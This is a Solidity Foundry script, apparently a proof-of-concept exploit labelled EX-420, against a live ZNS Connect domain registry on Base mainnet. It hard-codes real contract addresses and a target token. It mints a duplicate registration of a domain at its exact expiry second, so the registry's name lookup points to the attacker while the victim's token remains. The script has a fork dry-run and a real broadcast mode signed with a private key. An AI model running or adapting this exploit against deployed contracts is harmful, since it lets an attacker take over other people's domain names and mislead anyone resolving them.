// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IRegistry {
    struct RegistryData { address owner; string domainName; uint16 lengthOfDomain; uint256 expirationDate; }
    function name() external view returns (string memory);
    function symbol() external view returns (string memory);
    function tld() external view returns (string memory);
    function tokenID() external view returns (uint256);
    function paused() external view returns (bool);
    function oracle() external view returns (address);
    function giftCard() external view returns (address);
    function domainLookup(string calldata) external view returns (uint256);
    function idToDomain(uint256) external view returns (string memory);
    function checkDomainStatus(uint256) external view returns (uint8);
    function registryLookupById(uint256) external view returns (RegistryData memory);
    function ownerOf(uint256) external view returns (address);
    function registryLookupByName(string calldata) external view returns (RegistryData memory);
    function priceToRegister(uint16) external view returns (uint256);
    function registerDomains(address[] calldata, string[] calldata, uint256[] calldata, address, uint256) external payable;
    function hasRole(bytes32, address) external view returns (bool);
    function DEFAULT_ADMIN_ROLE() external view returns (bytes32);
    function MAINTAINER_ROLE() external view returns (bytes32);
}

/// @notice EX-420 ZNS Connect exact-expiry duplicate registration (Base mainnet chain id 8453).
/// PHASE=dryrun : fork simulation at exact expiry (warps to exp; no key, no broadcast)
/// PHASE=register / PHASE=broadcast : real broadcast, ONLY executable when chain timestamp is at expiry;
///                 requires CONFIRM_BROADCAST and ACKNOWLEDGE_NO_GO (NO-GO economic verdict).
contract EX420Expiry is Script {
    address constant REG = 0x55B867a955e4384bcAc03eF7F2E492F68016C152;
    address constant ORACLE = 0xc11eE6C94A86e18481d9206c29ECDd3B40C59898;
    address constant GIFT = 0xFb2Cd41a8aeC89EFBb19575C6c48d872cE97A0A5;
    uint256 constant PIN = 77432694;
    address constant SIM = address(0xBEEF);

    function run() external {
        require(block.chainid == 8453, "EX420: wrong chain id (Base 8453)");
        IRegistry r = IRegistry(REG);
        require(keccak256(bytes(r.symbol())) == keccak256(bytes(".boss")), "EX420: symbol mismatch");
        require(!r.paused(), "EX420: registry paused");
        require(r.oracle() == ORACLE && r.giftCard() == GIFT, "EX420: oracle/gift mismatch");
        require(r.hasRole(r.DEFAULT_ADMIN_ROLE(), 0x2C020c499FE84438724A028EA937D55C159A4990), "EX420: admin changed");
        require(r.hasRole(r.MAINTAINER_ROLE(), 0x2C020c499FE84438724A028EA937D55C159A4990), "EX420: maintainer changed");

        string memory label = vm.envOr("LABEL", string("t"));
        uint256 tok = vm.envOr("TARGET_TOKEN_ID", uint256(3085));
        IRegistry.RegistryData memory rd = r.registryLookupById(tok);
        require(keccak256(bytes(rd.domainName)) == keccak256(bytes(label)), "EX420: tokenId/label mismatch");
        require(rd.owner != address(0), "EX420: target has no owner");
        uint256 exp = rd.expirationDate;
        uint256 price = r.priceToRegister(1);

        string memory phase = vm.envOr("PHASE", string("dryrun"));
        if (keccak256(bytes(phase)) == keccak256(bytes("dryrun"))) {
            _dryrun(r, label, tok, exp, price);
        } else if (keccak256(bytes(phase)) == keccak256(bytes("register")) || keccak256(bytes(phase)) == keccak256(bytes("broadcast"))) {
            require(
                keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) ==
                    keccak256(bytes("YES_I_UNDERSTAND_EX420")),
                "EX420: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX420"
            );
            require(
                keccak256(bytes(vm.envOr("ACKNOWLEDGE_NO_GO", string("")))) ==
                    keccak256(bytes("YES_I_UNDERSTAND_EX420_NO_MARKET")),
                "EX420: NO-GO verdict; set ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_EX420_NO_MARKET only with an independent verified buyer"
            );
            uint256 window = vm.envOr("BOUNDARY_WINDOW", uint256(5));
            require(block.timestamp <= exp, "EX420: target already expired; boundary passed");
            require(exp - block.timestamp <= window, "EX420: too early; wait until <=5s before exact expiry");
            uint256 pk = vm.envUint("PRIVATE_KEY");
            address who = vm.addr(pk);
            vm.startBroadcast(pk);
            _mint(r, who, label, exp, price);
            vm.stopBroadcast();
            uint256 newId = r.domainLookup(label);
            require(r.ownerOf(newId) == who, "EX420: broadcast did not mint attacker");
            console2.log("broadcast_label", label);
            console2.log("broadcast_expiry", exp);
            console2.log("broadcast_new_token_id", newId);
            console2.log("broadcast_price_wei", price);
        } else {
            revert("EX420: PHASE must be dryrun|register");
        }
    }

    function _mint(IRegistry r, address who, string memory label, uint256 exp, uint256 price) internal {
        address[] memory owners = new address[](1); owners[0] = who;
        string[] memory names = new string[](1); names[0] = label;
        uint256[] memory expiries = new uint256[](1); expiries[0] = 1;
        r.registerDomains{value: price}(owners, names, expiries, address(0), 0);
        require(r.checkDomainStatus(r.domainLookup(label)) == 1, "EX420: new token not registered");
        require(r.registryLookupByName(label).owner == who, "EX420: canonical owner not attacker");
    }

    function _dryrun(IRegistry r, string memory label, uint256 tok, uint256 exp, uint256 price) internal {
        address victim = r.registryLookupById(tok).owner;
        vm.warp(exp);
        require(r.checkDomainStatus(tok) == 0, "EX420: status at expiry not AVAILABLE");
        vm.deal(SIM, price);
        uint256 beforeId = r.tokenID();
        vm.startPrank(SIM);
        _mint(r, SIM, label, exp, price);
        vm.stopPrank();
        uint256 newId = r.domainLookup(label);
        require(newId != tok, "EX420: no duplicate id");
        require(r.ownerOf(tok) == victim, "EX420: victim token changed");
        console2.log("dryrun_label", label);
        console2.log("dryrun_victim", victim);
        console2.log("dryrun_expiry", exp);
        console2.log("dryrun_price_wei", price);
        console2.log("dryrun_tokenID_before", beforeId);
        console2.log("dryrun_new_token_id", newId);
        console2.log("dryrun_canonical_owner", r.registryLookupByName(label).owner);
    }
}
